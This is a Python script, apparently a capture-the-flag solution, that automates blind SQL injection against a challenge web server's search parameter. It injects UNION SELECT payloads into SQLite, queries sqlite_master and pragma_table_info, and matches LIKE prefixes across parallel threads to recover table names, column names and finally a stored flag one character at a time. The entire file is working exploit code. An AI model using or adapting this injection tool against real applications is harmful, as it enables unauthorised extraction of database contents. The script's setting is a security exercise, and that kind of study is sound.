import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

URL = "http://ssof2526.challenges.cwte.me:25262/?search="   
ALLOWED_CHARS = " :abcdefghijklmnopqrstuvwxyz_{}"

session = requests.session()
session.get(URL)


def escape_like(s):
    """Escape special LIKE characters: % and _"""
    return s.replace('\\', '\\\\').replace('_', '\\_').replace('%', '\\%')


def check_char(base_string, char, payload_function):
    """Function for parallel requests"""
    candidate = base_string + char
    try:
        r = session.get(URL + payload_function(candidate, len(candidate)))
        n = r.text.split("Found ")[1].split(" ")[0]
        if n != "0":
            return candidate
    except (IndexError, Exception):
        pass
    return None


def get_content(payload_function, allowed_chars):
    results = []
    # Find first characters in parallel
    with ThreadPoolExecutor(max_workers=10) as executor:
        futures = {executor.submit(check_char, "", char, payload_function): char 
                   for char in allowed_chars}
        for future in as_completed(futures):
            result = future.result()
            if result:
                results.append(result)
    
    # Extend each result with threading
    final_results = results.copy()
    while results:
        new_results = []
        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = []
            for base_string in results:
                for char in allowed_chars:
                    futures.append(executor.submit(check_char, base_string, char, payload_function))
            for future in as_completed(futures):
                result = future.result()
                if result:
                    new_results.append(result)
        if new_results:
            final_results = new_results
        results = new_results
        print("Building states:", results)
    return final_results


def tables(match, i):
    escaped = escape_like(match)
    return f"q' UNION SELECT tbl_name, type, NULL FROM sqlite_master WHERE type='table' AND substr(tbl_name,1,{i}) LIKE '{escaped}' ESCAPE '\\'; --"  


def columns(table_name, match, i):
    escaped = escape_like(match)
    return f"q' UNION SELECT name, NULL, NULL FROM pragma_table_info('{table_name}') WHERE substr(name,1,{i}) LIKE '{escaped}' ESCAPE '\\'; --"  


def columns_content(table_name, column_name, match, i):
    escaped = escape_like(match)
    return f"q' UNION SELECT {column_name}, NULL, NULL FROM {table_name} WHERE substr({column_name},1,{i}) LIKE '{escaped}' ESCAPE '\\'; --"


def main(): 
    # ------------- Find table names ------------------------
    print("==== Table names ====")
    table_names = get_content(tables, ALLOWED_CHARS)
    print(f"Tables found: {table_names}\n")

    # ------------- Find columns for each table ------------------------
    all_columns = {}
    for table_name in table_names:
        print(f"==== Columns in table '{table_name}' ====")
        cols = get_content(lambda m, i: columns(table_name, m, i), ALLOWED_CHARS)
        all_columns[table_name] = cols
        print(f"Columns in {table_name}: {cols}\n")

    # ------------- Extract content from last discovered table ------------------------
    target_table = table_names[-1]
    target_column = all_columns[target_table][-1]
    
    print(f"==== Extracting content from {target_table}.{target_column} ====")
    content = get_content(lambda m, i: columns_content(target_table, target_column, m, i), ALLOWED_CHARS)
    print(f"FLAG: {content}\n")


if __name__ == "__main__":
    main()
